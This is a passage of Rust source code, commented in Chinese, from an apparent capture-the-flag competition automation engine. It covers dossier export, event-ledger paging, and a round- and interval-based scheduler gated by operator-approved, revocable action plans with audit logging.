        for src in [p.events_file(), p.events_rotated_file()] {
            if let Ok(raw) = std::fs::read_to_string(&src) {
                for l in raw.lines() {
                    if let Ok(v) = serde_json::from_str::<serde_json::Value>(l) {
                        ev_lines.push(format!(
                            "| {} | {} | {} | {} |",
                            v["seq"],
                            v["ts_ms"],
                            v["type"].as_str().unwrap_or("-"),
                            v["target_id"].as_str().unwrap_or("-")
                        ));
                    }
                }
            }
        }
        let total_events = ev_lines.len();
        let ev_lines: Vec<String> = ev_lines.into_iter().rev().take(300).collect();
        let timeline = format!(
            "# 关键事件时间线（最新 {} / 共 {} 行——全量见 audit/）\n\n| seq | ts_ms | type | target |\n|---|---|---|---|\n{}\n",
            ev_lines.len(),
            total_events,
            ev_lines.join("\n")
        );
        std::fs::write(dir.join("timeline.md"), timeline)
            .map_err(|e| format!("timeline 写盘失败: {e}"))?;
        files += 1;

        // ---- usage.csv：用量台账（UTC 日界——账本全史）----
        let mut csv = String::from("date,input_tokens,output_tokens,llm_calls\n");
        if let Ok(raw) = std::fs::read_to_string(p.usage_file())
            && let Ok(ledger) = serde_json::from_str::<crate::model::UsageLedger>(&raw)
        {
            for (day, u) in &ledger.days {
                csv.push_str(&format!(
                    "{},{},{},{}\n",
                    day, u.input_tokens, u.output_tokens, u.llm_calls
                ));
            }
        }
        std::fs::write(dir.join("usage.csv"), csv)
            .map_err(|e| format!("usage.csv 写盘失败: {e}"))?;
        files += 1;

        // ---- README.md：统计头（recap_stats 同源）+ 目录导览 ----
        let stats = self.recap_stats()?;
        let ds_state = ds["state"].as_str().unwrap_or("-");
        let readme = format!(
            "# 勾陈赛后战报\n\n- 数据集状态：{ds_state}（标签：{label}）\n- 导出时刻：{}\n- 议题：{}（含研判档 {analyzed}）\n- 流水线：终态 {} · 成功 {}（{}%）\n- 得分物：{}\n\n## 目录导览\n\n- `timeline.md`——关键事件时间线（最新 300 行）\n- `audit/`——事件流水与升格台账原文照搬\n- `records/issues/`——议题研判全档（清单见 `issues_manifest.json`）\n- `records/pipe_runs|flags|entries|captures|diagnostics/`——台账照搬\n- `usage.csv`——用量台账（UTC 日界）\n\n只读导出——数据面零改动；重复导出落新目录不覆盖。\n",
            now_ms(),
            issues.len(),
            stats["pipes"]["terminal"],
            stats["pipes"]["ok"],
            stats["pipes"]["ok_rate_pct"],
            stats["flags"]["total"],
        );
        std::fs::write(dir.join("README.md"), readme)
            .map_err(|e| format!("README 写盘失败: {e}"))?;
        files += 1;

        self.key_event(
            "dossier_export",
            None,
            serde_json::json!({"dir": dir.display().to_string(), "files": files}),
        );
        let mut v = serde_json::json!({
            "exported": true,
            "dir": dir.display().to_string(),
            "files": files,
            "issues_total": issues.len(),
            "with_analysis": analyzed,
        });
        if !copy_notes.is_empty() {
            v["notes"] = serde_json::json!(copy_notes);
        }
        Ok(v)
    }

    /// 关键事件账本回读（event_list 臂）：events.jsonl + 轮转一代
    /// （events.1.jsonl）全量装载 → 类型前缀过滤 → before_seq 游标翻页 →
    /// 最新优先返回。读面——不受急停/赛后闸（史册回查正是赛后动作）。
    /// 账本文件帽 2000 行（EVENTS_ROTATE_LINES），整读零成本；页帽 200。
    pub fn event_list(
        &self,
        type_prefix: Option<&str>,
        limit: usize,
        before_seq: Option<u64>,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        // 轮转代在前（seq 更小）、当前文件在后——同代内装载序即 seq 序；
        // 换代重置由数据集手术闸管（归档整树搬走），两代不会跨代混载。
        let mut all: Vec<serde_json::Value> = Vec::new();
        for src in [p.events_rotated_file(), p.events_file()] {
            let Ok(raw) = std::fs::read_to_string(&src) else {
                continue;
            };
            for l in raw.lines() {
                if let Ok(v) = serde_json::from_str::<serde_json::Value>(l) {
                    all.push(v);
                }
            }
        }
        let prefix = type_prefix.map(str::trim).filter(|s| !s.is_empty());
        let mut matched: Vec<&serde_json::Value> = all
            .iter()
            .filter(|v| {
                prefix.is_none_or(|p| {
                    v.get("type")
                        .and_then(|t| t.as_str())
                        .is_some_and(|t| t.starts_with(p))
                })
            })
            .filter(|v| {
                before_seq
                    .is_none_or(|b| v.get("seq").and_then(|s| s.as_u64()).is_none_or(|s| s < b))
            })
            .collect();
        // 稳妥起见显式按 seq 排（装载序即 seq 序是文件形态推断，不靠它）。
        matched.sort_by_key(|v| v.get("seq").and_then(|s| s.as_u64()).unwrap_or(0));
        let total = matched.len();
        let cap = limit.clamp(1, 200);
        // 最新优先——取 seq 最大的 cap 条（降序直出，UI 首屏即最新）。
        let page: Vec<serde_json::Value> = matched
            .iter()
            .rev()
            .take(cap)
            .map(|v| (*v).clone())
            .collect();
        let has_more = total > page.len();
        let oldest = page
            .last()
            .and_then(|v| v.get("seq").and_then(|s| s.as_u64()));
        Ok(serde_json::json!({
            "total_matched": total,
            "returned": page.len(),
            "has_more": has_more,
            "oldest_seq": oldest,
            "items": page,
        }))
    }

    // -----------------------------------------------------------------------
    // 周期调度器 + 行动计划（批次 C）
    // -----------------------------------------------------------------------
    //
    // **NTP 运维注记**：轮次锚定与固定间隔都依赖本机墙钟——开赛前对时
    // （NTP），时钟漂移会造成发车错轮/间隔漂移；调度表运行态（last_fired_*）
    // 以本机时钟落档，回溯审计先核时钟。
    //
    // 触发三型：轮次锚定（档案 RoundAnchor + 轮内偏移；发车点落维护窗口
    // 推迟到窗口尾同轮补发）/ 固定间隔（装载即重臂，历史欠账不补）/ 事件
    // 触发（probe 重置疑似入队，冷却窗口防风暴）。错过轮次 = tick 看到本
    // 轮已过且未发只补当前轮，跨轮跳过 + key_event 不补发。赛后闸复用
    // ensure_match_live（闸内暂停，复赛重启恢复）；estop 暂停全部、release
    // 恢复。免审红线：启用/发车必须挂 approved 计划——无批拒臂。

    /// 调度表装载（mtime 热重载统一：mtime 未变吃缓存；引擎回写后缓存
    /// 自失效——数据文件生效语义：执行中用已加载版本、下一轮生效）。
    fn load_schedules_cached(&self) -> Result<Vec<Schedule>, String> {
        let cfg = self.require_config_dir()?;
        let mtime = std::fs::metadata(ScheduleStore::path(cfg))
            .and_then(|m| m.modified())
            .ok();
        {
            let cache = self.sched_cache.lock();
            if let (Some(mt), Some((cmt, list))) = (mtime, cache.as_ref())
                && mt == *cmt
            {
                return Ok(list.clone());
            }
        }
        let list = ScheduleStore::load(cfg)?;
        // 条目域校验（手编热重载与工具面同校验——坏条目诚实拒，不做静默
        // 降级；调度器在 tick 顶把这个 Err 转成挂起注记，操作员可见）。
        for s in &list {
            s.validate_fields()
                .map_err(|e| format!("调度表条目非法: {e}（需人工修复）"))?;
        }
        *self.sched_cache.lock() = mtime.map(|mt| (mt, list.clone()));
        Ok(list)
    }

    /// 计划表装载（mtime 热重载同上）。
    fn load_plans_cached(&self) -> Result<Vec<Plan>, String> {
        let cfg = self.require_config_dir()?;
        let mtime = std::fs::metadata(PlanStore::path(cfg))
            .and_then(|m| m.modified())
            .ok();
        {
            let cache = self.plans_cache.lock();
            if let (Some(mt), Some((cmt, list))) = (mtime, cache.as_ref())
                && mt == *cmt
            {
                return Ok(list.clone());
            }
        }
        let list = PlanStore::load(cfg)?;
        // 条目校验（手编面与工具面同校验——计划是免审自动化凭证，坏条目
        // 诚实拒不静默载入；空 plan_id / 坏 status 词等全部拦在装载口）。
        for p in &list {
            p.validate()
                .map_err(|e| format!("计划表条目非法: {e}（需人工修复）"))?;
        }
        *self.plans_cache.lock() = mtime.map(|mt| (mt, list.clone()));
        Ok(list)
    }

    /// 计划表回写 + 缓存失效（plan_* 臂共用——单一漏斗）。
    fn save_plans(&self, plans: &[Plan]) -> Result<(), String> {
        let cfg = self.require_config_dir()?;
        PlanStore::save(cfg, plans)?;
        *self.plans_cache.lock() = None;
        Ok(())
    }

    /// 调度表回写 + 缓存失效（schedule_* 臂与发车回写共用）。
    fn save_schedules(&self, schedules: &[Schedule]) -> Result<(), String> {
        let cfg = self.require_config_dir()?;
        ScheduleStore::save(cfg, schedules)?;
        *self.sched_cache.lock() = None;
        Ok(())
    }

    /// 计划批准闸（免审自动化唯一凭证）：plan_id 必须 approved 且 cover
    /// 含本调度。返回计划（发车事件留痕带计划号）。
    fn sched_plan_gate(&self, sched: &Schedule) -> Result<Plan, String> {
        let plans = self.load_plans_cached()?;
        let plan = plans
            .iter()
            .find(|p| p.plan_id == sched.plan_id)
            .ok_or_else(|| {
                format!(
                    "挂靠计划不存在: {}（plans.json 缺此条——计划面重建后调度须重挂）",
                    sched.plan_id
                )
            })?;
        if plan.status != plan_status::APPROVED {
            return Err(format!(
                "挂靠计划未批准（status={}）——免审自动化必须持批准计划（plan_approve）",
                plan.status
            ));
        }
        if !plan.cover.iter().any(|c| c == &sched.sched_id) {
            return Err(format!(
                "不在计划 {} 覆盖面内（cover 不含本 sched_id）——修订出新计划并重新批准",
                plan.plan_id
            ));
        }
        Ok(plan.clone())
    }

    /// 单次发车（tick 与 schedule_run_now 共用执行臂；计划闸 + 调度闸链）。
    /// `round` = round_anchored 发车所属轮次（回写 last_round_fired 用；
    /// 手动 run_now 传 None——不消费轮次标记，防双发语义保留给自动发车）。
    /// 手动路径 run_now 自带操作员授权，不走计划闸；tick 路径必过。
    fn sched_fire(
        self: &Arc<Self>,
        sched: &Schedule,
        round: Option<u64>,
        plan: Option<Plan>,
    ) -> serde_json::Value {
        let now = now_ms();
        let dispatched = self.pipe_run(
            &sched.pipe_id,
            &sched.target_ids,
            &sched.entry_ids,
            sched.entry_id.as_deref(),
            sched.cmd.as_deref(),
            sched.timeout_secs,
            &sched.vars,
            // 代班预授权：tick 自动发车必过计划闸（plan=Some = 已批且覆盖）
            // ——计划批准即预授权承担审批；手动路径 run_now 另臂传 true。
            plan.is_some(),
        );
        let result = match &dispatched {
            Ok(v) => serde_json::json!({ "ok": true, "runs": v["runs"], "count": v["count"] }),
            Err(e) => serde_json::json!({ "ok": false, "error": e }),
        };
        // 运行态回写（round 轮次标记只由自动发车消费——手动不占轮）。
        if (round.is_some() || plan.is_some())
            && let Ok(cfg) = self.require_config_dir()
            && let Ok(mut list) = ScheduleStore::load(cfg)
        {
            if let Some(s) = list.iter_mut().find(|s| s.sched_id == sched.sched_id) {
                s.last_fired_ms = Some(now);
                if let Some(r) = round {
                    s.last_round_fired = Some(r);
                }
                s.last_result = Some(result.clone());
            }
            if let Err(e) = ScheduleStore::save(cfg, &list) {
                self.startup_notes
                    .lock()
                    .push(format!("调度运行态回写失败（{}）: {e}", sched.sched_id));
            }
            *self.sched_cache.lock() = None;
        }
        // 全程 key_event 留痕（计划号+契约+目标+结果摘要）。
        self.key_event(
            if result["ok"].as_bool().unwrap_or(false) {
                event_type::SCHED_FIRED
            } else {
                event_type::SCHED_FIRE_FAILED
            },
            sched.target_ids.first().map(|s| s.as_str()),
            serde_json::json!({
                "sched_id": &sched.sched_id,
                "kind": &sched.kind,
                "plan_id": plan.as_ref().map(|p| p.plan_id.clone()),
                "pipe_id": &sched.pipe_id,
                "targets": &sched.target_ids,
                "round": round,
                "result": result,
            }),
        );
        result
    }

    /// 调度 tick 单步（线程每 tick 调一次；测试直接同步调）。闸链：estop /
    /// 赛后 → 暂停投影返回；随后按型判定发车点。
    pub fn sched_tick(self: &Arc<Self>) {
        if self.estop.load(Ordering::SeqCst) {
            *self.sched_pause.lock() = "急停冻结——调度暂停（release 恢复）".to_string();
            return;
        }
        if let Err(e) = self.ensure_match_live() {
            *self.sched_pause.lock() = format!("赛后边界——调度暂停（{e}）");
            return;
        }
        let schedules = match self.load_schedules_cached() {
            Ok(l) => l,
            Err(e) => {
                *self.sched_pause.lock() = format!("调度表装载失败——调度暂停: {e}");
                return;
            }
        };
        *self.sched_pause.lock() = String::new();
        let now = now_ms();

        // 事件型出队（到点项；入队时已验 enabled/目标覆盖/冷却——出队再验
        // enabled 防窗口期禁用后仍发）。
        let due_events: Vec<String> = {
            let mut queue = self.sched_pending.lock();
            let due: Vec<String> = queue
                .iter()
                .filter(|(_, due_ms)| now >= **due_ms)
                .map(|(id, _)| id.clone())
                .collect();
            for id in &due {
                queue.remove(id);
            }
            due
        };
        for sched_id in due_events {
            let mut hit = None;
            for s in &schedules {
                if s.sched_id == sched_id && s.enabled && s.kind == sched_kind::EVENT_RESET {
                    hit = Some(s.clone());
                    break;
                }
            }
            if let Some(s) = hit {
                let plan = match self.sched_plan_gate(&s) {
                    Ok(p) => Some(p),
                    Err(e) => {
                        self.sched_record_failure(&s, None, None, e);
                        continue;
                    }
                };
                self.sched_fire(&s, None, plan);
            }
        }

        // 时间型发车点判定。轮次锚定的档案锚点整 tick 只解析一次（存在启用
        // 轮次调度才解析）——档案缺席/未声明轮次 = 挂起注记 + 本 tick 跳过
        // 轮次臂（interval/事件臂不受影响；档案是数据文件，补齐后下 tick 自愈）。
        type RoundCtx = Result<(u64, u64, Option<crate::profile::MaintenanceWindow>), String>;
        let round_ctx: Option<RoundCtx> = if schedules
            .iter()
            .any(|s| s.enabled && s.kind == sched_kind::ROUND)
        {
            Some((|| {
                let cfg = self.require_config_dir()?;
                let profile = ProfileRegistry::new(cfg).resolve(None)?;
                let anchor = profile.round.ok_or_else(|| {
                    "轮次锚定调度在册但档案未声明 scoring.round——调度挂起".to_string()
                })?;
                Ok((anchor.start_ms, anchor.duration_secs, profile.maintenance))
            })())
        } else {
            None
        };
        for s in &schedules {
            if !s.enabled {
                continue;
            }
            match s.kind.as_str() {
                sched_kind::ROUND => {
                    let Some(ctx) = round_ctx.as_ref() else {
                        continue;
                    };
                    let (start_ms, dur_secs, maint) = match ctx {
                        Ok(t) => (t.0, t.1, t.2.clone()),
                        Err(e) => {
                            self.sched_pause_note_set(e);
                            continue;
                        }
                    };
                    // 锚点形参（current_round/fire_offset_secs 消费——轮次
                    // 数学单一真相源在 profile）。
                    let anchor = crate::profile::RoundAnchor {
                        start_ms,
                        duration_secs: dur_secs,
                        raw_start: String::new(),
                        raw_duration: String::new(),
                    };
                    let Some(round) = anchor.current_round(now) else {
                        continue; // 未开赛
                    };
                    let last = s.last_round_fired.unwrap_or(0);
                    if last >= round {
                        continue; // 本轮已发
                    }
                    // 维护窗口避让（fire_offset_secs 不读 self——借锚点形参只为
                    // 语义归属；无窗口原样透传）。
                    let offset = anchor.fire_offset_secs(s.round_offset_secs, maint.as_ref());
                    let fire_at = anchor.round_start_ms(round) + offset * 1000;
                    if now < fire_at {
                        continue; // 未到点
                    }
                    // 闸拒挂起（内存兜底——账本回写失败时同样不逐 tick 重判）。
                    if self
                        .sched_rearm
                        .lock()
                        .get(&s.sched_id)
                        .is_some_and(|&t| now < t)
                    {
                        continue;
                    }
                    let plan = match self.sched_plan_gate(s) {
                        Ok(p) => p,
                        Err(e) => {
                            self.sched_record_failure(
                                s,
                                Some(round),
                                anchor.next_boundary_ms(now),
                                e,
                            );
                            continue;
                        }
                    };
                    // 跨轮跳过留痕（上次发车距今隔 ≥1 轮 = 中间轮错过不补）。
                    if last > 0 && round - last > 1 {
                        self.key_event(
                            event_type::SCHED_MISSED,
                            s.target_ids.first().map(|x| x.as_str()),
                            serde_json::json!({
                                "sched_id": &s.sched_id,
                                "missed_rounds": (last + 1, round - 1),
                                "resumed_at_round": round,
                                "note": "停机/暂停跨轮——错过轮次跳过不补（事件可查）",
                            }),
                        );
                    }
                    self.sched_fire(s, Some(round), Some(plan));
                }
                sched_kind::INTERVAL => {
                    // 装载即重臂：锚点 = max(装载/启用时刻, 上次发车)——历史
                    // 欠账不补，进程内节奏稳定。
                    let rearm = *self
                        .sched_rearm
                        .lock()
                        .entry(s.sched_id.clone())
                        .or_insert(now);
                    let anchor = rearm.max(s.last_fired_ms.unwrap_or(0));
                    if now < anchor + s.interval_secs * 1000 {
                        continue;
                    }
                    let plan = match self.sched_plan_gate(s) {
                        Ok(p) => p,
                        Err(e) => {
                            self.sched_record_failure(s, None, None, e);
                            continue;
                        }
                    };
                    self.sched_fire(s, None, Some(plan));
                }
                _ => {}
            }
        }
    }

    /// 发车点被计划闸拒的记账（不炸 tick）：**发车点一次性消费，成败同记**
    /// ——与 sched_fire 同一套账本语义（last_* 照写 + last_result 留因 +
    /// key_event 留痕），区别只在 ok=false。不消费发车点的话，拒绝会在
    /// 后续每个 tick 重新判定（逐秒刷盘刷事件的风暴——操作员撤销计划而
    /// 调度仍启用时必现）。
    ///
    /// `hold_until`：round 型传下轮起点（挂起到下轮）；其余传 None（内存
    /// 重臂面 = 此刻——interval 锚点 / event 冷却都从这次尝试起算）。
    fn sched_record_failure(
        &self,
        sched: &Schedule,
        round: Option<u64>,
        hold_until: Option<u64>,
        error: String,
    ) {
        let result = serde_json::json!({ "ok": false, "error": error });
        let now = now_ms();
        if let Ok(cfg) = self.require_config_dir()
            && let Ok(mut list) = ScheduleStore::load(cfg)
        {
            if let Some(s) = list.iter_mut().find(|s| s.sched_id == sched.sched_id) {
                s.last_fired_ms = Some(now);
                if let Some(r) = round {
                    s.last_round_fired = Some(r);
                }
                s.last_result = Some(result.clone());
            }
            if let Err(e) = ScheduleStore::save(cfg, &list) {
                self.startup_notes
                    .lock()
                    .push(format!("调度失败态回写失败（{}）: {e}", sched.sched_id));
            }
            *self.sched_cache.lock() = None;
        }
        // 内存面兜底（账本回写失败也不逐 tick 重试）。
        self.sched_rearm
            .lock()
            .insert(sched.sched_id.clone(), hold_until.unwrap_or(now));
        self.key_event(
            event_type::SCHED_FIRE_FAILED,
            sched.target_ids.first().map(|s| s.as_str()),
            serde_json::json!({
                "sched_id": &sched.sched_id,
                "kind": &sched.kind,
                "plan_id": &sched.plan_id,
                "round": round,
                "result": result,
            }),
        );
    }

    /// tick 挂起原因投影（轮次锚定缺档案等——schedule_list/status 可见）。
    fn sched_pause_note_set(&self, note: &str) {
        let mut pause = self.sched_pause.lock();
        if pause.as_str() != note {
            *pause = note.to_string();
        }
    }

    /// probe 重置疑似钩子（事件触发入队——tick 出队统一过闸发车；目标
    /// 覆盖 + 冷却窗在入队口验，防重复入队）。
    pub fn sched_on_reset(&self, target_id: &str) {
        let Ok(schedules) = self.load_schedules_cached() else {
            return;
        };
        let now = now_ms();
        let mut queue = self.sched_pending.lock();
        for s in &schedules {
            if !s.enabled || s.kind != sched_kind::EVENT_RESET {
                continue;
            }
            if !s.target_ids.iter().any(|t| t == target_id) {
                continue;
            }
            if queue.contains_key(&s.sched_id) {
                continue; // 已在队
            }
            let cooled = match s.last_fired_ms {
                Some(t) => now.saturating_sub(t) >= s.cooldown_secs * 1000,
                None => true,
            };
            if !cooled {
                continue;
            }
            queue.insert(s.sched_id.clone(), now);
        }
    }

    // ---- 行动计划臂（plan_save/approve/revoke/list）----

    /// 计划提案（plan_save 臂）：新计划恒 proposed；plan_id 缺席自动生成，
    /// 显式给的必须不存在（修订 = 新计划重新批，不可原地改写已批凭证）。
    pub fn plan_save(&self, mut plan: Plan) -> Result<serde_json::Value, String> {
        if plan.plan_id.trim().is_empty() {
            plan.plan_id = new_id("plan");
        }
        // 引擎管理字段先钉死再校验（status 词表校验要求在场——调用方只供
        // title/note/cover/plan_id；schema/凭证态由引擎掌握）。
        plan.schema_version = crate::model::PLAN_SCHEMA_VERSION;
        plan.status = plan_status::PROPOSED.to_string();
        plan.approved = None;
        plan.revoked = None;
        plan.created_ms = now_ms();
        plan.validate()?;
        let mut plans = self.load_plans_cached()?;
        if plans.iter().any(|p| p.plan_id == plan.plan_id) {
            return Err(format!(
                "计划已存在: {}（修订 = 新建计划重新批准——换新 plan_id；批准/撤销走 plan_approve/plan_revoke）",
                plan.plan_id
            ));
        }
        plans.push(plan.clone());
        self.save_plans(&plans)?;
        Ok(serde_json::json!({ "saved": true, "plan": plan.project() }))
    }

    /// 计划批准（plan_approve 臂）：仅 proposed 可批；操作员署名必填留痕；
    /// 覆盖面交集的旧 approved 计划自动撤（修订语义接管，留痕 superseded_by）。
    pub fn plan_approve(&self, plan_id: &str, operator: &str) -> Result<serde_json::Value, String> {
        if operator.trim().is_empty() {
            return Err("operator 必填（批准留痕署名——免审凭证可追责）".to_string());
        }
        let mut plans = self.load_plans_cached()?;
        let now = now_ms();
        let mut superseded = Vec::new();
        {
            let plan = plans
                .iter_mut()
                .find(|p| p.plan_id == plan_id)
                .ok_or_else(|| format!("计划不存在: {plan_id}"))?;
            if plan.status != plan_status::PROPOSED {
                return Err(format!(
                    "仅 proposed 可批准（当前 status={}）——revoked/invalid 是终态（修订走新计划）",
                    plan.status
                ));
            }
            plan.status = plan_status::APPROVED.to_string();
            plan.approved = Some(serde_json::json!({ "at_ms": now, "operator": operator.trim() }));
            plan.updated_ms = Some(now);
            let cover: Vec<String> = plan.cover.clone();
            let pid = plan.plan_id.clone();
            for other in plans.iter_mut() {
                if other.plan_id == pid || other.status != plan_status::APPROVED {
                    continue;
                }
                if other.cover.iter().any(|c| cover.contains(c)) {
                    other.status = plan_status::REVOKED.to_string();
                    other.revoked = Some(serde_json::json!({
                        "at_ms": now,
                        "reason": "被新批准计划覆盖（修订接管）",
                        "superseded_by": &pid,
                    }));
                    other.updated_ms = Some(now);
                    superseded.push(other.plan_id.clone());
                }
            }
        }
        self.save_plans(&plans)?;
        self.key_event(
            event_type::PLAN_CHANGED,
            None,
            serde_json::json!({
                "plan_id": plan_id,
                "action": "approved",
                "operator": operator.trim(),
                "superseded": superseded,
            }),
        );
        let plan = plans
            .iter()
            .find(|p| p.plan_id == plan_id)
            .map(|p| p.project())
            .unwrap_or(serde_json::Value::Null);
        Ok(serde_json::json!({ "plan": plan, "superseded": superseded }))
    }

    /// 计划撤销（plan_revoke 臂）：proposed/approved 可撤；理由必填留痕。
    pub fn plan_revoke(&self, plan_id: &str, reason: &str) -> Result<serde_json::Value, String> {
        if reason.trim().is_empty() {
            return Err("reason 必填（撤销留痕——免审凭证废止必须可追溯）".to_string());
        }
        let mut plans = self.load_plans_cached()?;
        let now = now_ms();
        let plan = plans
            .iter_mut()
            .find(|p| p.plan_id == plan_id)
            .ok_or_else(|| format!("计划不存在: {plan_id}"))?;
        if plan.status != plan_status::PROPOSED && plan.status != plan_status::APPROVED {
            return Err(format!(
                "仅 proposed/approved 可撤（当前 status={}）",
                plan.status
            ));
        }
        plan.status = plan_status::REVOKED.to_string();
        plan.revoked = Some(serde_json::json!({ "at_ms": now, "reason": reason.trim() }));
        plan.updated_ms = Some(now);
        let proj = plan.project();
        self.save_plans(&plans)?;
        self.key_event(
            event_type::PLAN_CHANGED,
            None,
            serde_json::json!({ "plan_id": plan_id, "action": "revoked", "reason": reason.trim() }),
        );
        Ok(serde_json::json!({ "plan": proj }))
    }

    /// 计划清单（plan_list 臂；可选 status 过滤）。
    pub fn plan_list(&self, status: Option<&str>) -> Result<serde_json::Value, String> {
        if let Some(s) = status
            && !plan_status::ALL.contains(&s)
        {
            return Err(format!(
                "status 过滤值非法: {s}（允许 {}）",
                plan_status::ALL.join("|")
            ));
        }
        let plans = self.load_plans_cached()?;
        let items: Vec<_> = plans
            .iter()
            .filter(|p| status.is_none_or(|s| p.status == s))
            .map(|p| p.project())
            .collect();
        let count = items.len();
        Ok(serde_json::json!({ "count": count, "items": items }))
    }

    /// 赛后归档失效（dataset_archive 调用）：全部计划置 invalid + 全部启用
    /// 调度禁用（计划是调度发车的凭证——凭证失效调度必须同步停臂）。
    pub fn plans_invalidate_all(&self) {
        if self.require_config_dir().is_err() {
            return;
        }
        let now = now_ms();
        if let Ok(mut plans) = self.load_plans_cached() {
            let mut n = 0usize;
            for p in plans.iter_mut() {
                if p.status != plan_status::INVALID {
                    p.status = plan_status::INVALID.to_string();
                    p.revoked = Some(serde_json::json!({
                        "at_ms": now,
                        "reason": "数据集归档——赛后计划整体失效",
                    }));
                    p.updated_ms = Some(now);
                    n += 1;
                }
            }
            if n > 0 {
                if let Err(e) = self.save_plans(&plans) {
                    self.startup_notes
                        .lock()
                        .push(format!("赛后计划失效回写失败: {e}"));
                }
                self.key_event(
                    event_type::PLAN_CHANGED,
                    None,
                    serde_json::json!({ "action": "archived_invalid", "count": n }),
                );
            }
        }
        if let Ok(mut scheds) = self.load_schedules_cached() {
            let mut n = 0usize;
            for s in scheds.iter_mut() {
                if s.enabled {
                    s.enabled = false;
                    n += 1;
                }
            }
            if n > 0
                && let Err(e) = self.save_schedules(&scheds)
            {
                self.startup_notes
                    .lock()
                    .push(format!("赛后调度禁用回写失败: {e}"));
            }
        }
    }

    // ---- 调度臂（schedule_save/enable/disable/remove/list/run_now）----

    /// 调度保存（schedule_save 臂）：保存即校验非法拒存；enabled 恒 false
    ///（启用走 schedule_enable 计划批准闸）；启用中的调度不可覆盖改（先禁）。
    pub fn schedule_save(&self, mut sched: Schedule) -> Result<serde_json::Value, String> {
        // schema 由引擎钉死（调用方只供业务字段——校验词表要求在场）。
        sched.schema_version = crate::model::SCHED_SCHEMA_VERSION;
        sched.validate()?;
        let mut list = self.load_schedules_cached()?;
        if let Some(old) = list.iter_mut().find(|s| s.sched_id == sched.sched_id) {
            if old.enabled {
                return Err(format!(
                    "调度 {} 在启用中——先 schedule_disable 再改（运行态改写会撕裂发车记账）",
                    sched.sched_id
                ));
            }
            // 编辑保留运行态（last_* 是发车记账——草稿改写不丢史）。
            let last_fired_ms = old.last_fired_ms;
            let last_round_fired = old.last_round_fired;
            let last_result = old.last_result.clone();
            *old = sched.clone();
            old.last_fired_ms = last_fired_ms;
            old.last_round_fired = last_round_fired;
            old.last_result = last_result;
        } else {
            list.push(sched.clone());
        }
        self.save_schedules(&list)?;
        // 改写 = 重臂面归零（草稿态才可改——启用走 schedule_enable 重置锚点；
        // 清掉旧 kind 遗留的闸拒挂起/锚点）。
        self.sched_rearm.lock().remove(&sched.sched_id);
        Ok(serde_json::json!({ "saved": true, "schedule": sched.project() }))
    }

    /// 调度启用（schedule_enable 臂）：计划批准闸（approved 且 cover 含本
    /// 调度）+ 契约在场预检；interval 重臂锚点 = 此刻。
    pub fn schedule_enable(&self, sched_id: &str) -> Result<serde_json::Value, String> {
        let mut list = self.load_schedules_cached()?;
        let sched = list
            .iter()
            .find(|s| s.sched_id == sched_id)
            .ok_or_else(|| format!("调度不存在: {sched_id}"))?
            .clone();
        if sched.enabled {
            return Ok(serde_json::json!({
                "schedule": sched.project(),
                "note": "已在启用中（幂等）",
            }));
        }
        self.sched_plan_gate(&sched)?;
        // 契约在场预检（fail 早于第一次发车——pipe_run 前置臂仍会全查）。
        {
            let (pipes, _) = self.load_pipes()?;
            if !pipes.iter().any(|p| p.pipe_id == sched.pipe_id) {
                return Err(format!(
                    "契约不存在: {}（pipe_list 查看在场清单——调度启用前置预检）",
                    sched.pipe_id
                ));
            }
        }
        if let Some(s) = list.iter_mut().find(|s| s.sched_id == sched_id) {
            s.enabled = true;
        }
        self.save_schedules(&list)?;
        self.sched_rearm
            .lock()
            .insert(sched_id.to_string(), now_ms());
        self.sched_pending.lock().remove(sched_id);
        self.key_event(
            event_type::SCHED_CHANGED,
            sched.target_ids.first().map(|s| s.as_str()),
            serde_json::json!({ "sched_id": sched_id, "action": "enabled", "plan_id": &sched.plan_id }),
        );
        let sched = list
            .iter()
            .find(|s| s.sched_id == sched_id)
            .map(|s| s.project())
            .unwrap_or(serde_json::Value::Null);
        Ok(serde_json::json!({ "schedule": sched }))
    }

    /// 调度禁用（schedule_disable 臂）。
    pub fn schedule_disable(&self, sched_id: &str) -> Result<serde_json::Value, String> {
        let mut list = self.load_schedules_cached()?;
        let sched = list
            .iter()
            .find(|s| s.sched_id == sched_id)
            .ok_or_else(|| format!("调度不存在: {sched_id}"))?
            .clone();
        if !sched.enabled {
            return Ok(serde_json::json!({
                "schedule": sched.project(),
                "note": "已在禁用中（幂等）",
            }));
        }
        if let Some(s) = list.iter_mut().find(|s| s.sched_id == sched_id) {
            s.enabled = false;
        }
        self.save_schedules(&list)?;
        self.sched_pending.lock().remove(sched_id);
        self.key_event(
            event_type::SCHED_CHANGED,
            sched.target_ids.first().map(|s| s.as_str()),
            serde_json::json!({ "sched_id": sched_id, "action": "disabled" }),
        );
        let sched = list
            .iter()
            .find(|s| s.sched_id == sched_id)
            .map(|s| s.project())
            .unwrap_or(serde_json::Value::Null);
        Ok(serde_json::json!({ "schedule": sched }))
    }

    /// 调度移除（schedule_remove 臂）：启用中诚实拒（先禁用再移除）。
    pub fn schedule_remove(&self, sched_id: &str) -> Result<serde_json::Value, String> {
        let mut list = self.load_schedules_cached()?;
        let idx = list
            .iter()
            .position(|s| s.sched_id == sched_id)
            .ok_or_else(|| format!("调度不存在: {sched_id}"))?;
        if list[idx].enabled {
            return Err(format!(
                "调度 {} 在启用中——先 schedule_disable 再移除",
                sched_id
            ));
        }
        list.remove(idx);
        self.save_schedules(&list)?;
        self.sched_pending.lock().remove(sched_id);
        self.sched_rearm.lock().remove(sched_id);
        Ok(serde_json::json!({ "removed": true, "sched_id": sched_id }))
    }

    /// 调度详情（schedule_get 臂）：**全量记录**（数据文件原形——可编辑业务
    /// 字段 + 引擎回写运行态 last_* 原样在场）。列表投影是行级（无目标清单/
    /// 偏移/变量），编辑面预填与发车前核对走本臂；schedule_save 重存时
    /// last_* 以盘上为准（入参带来的不采信）。
    pub fn schedule_get(&self, sched_id: &str) -> Result<serde_json::Value, String> {
        let sched = self
            .load_schedules_cached()?
            .into_iter()
            .find(|s| s.sched_id == sched_id)
            .ok_or_else(|| format!("调度不存在: {sched_id}"))?;
        serde_json::to_value(&sched).map_err(|e| format!("调度投影失败: {e}"))
    }

    /// 调度清单（schedule_list 臂）：行投影 + 调度器状态段（暂停原因投影）。
    pub fn schedule_list(&self) -> Result<serde_json::Value, String> {
        let list = self.load_schedules_cached()?;
        let enabled = list.iter().filter(|s| s.enabled).count();
        let pause = self.sched_pause.lock().clone();
        let items: Vec<_> = list.iter().map(|s| s.project()).collect();
        let count = items.len();
        Ok(serde_json::json!({
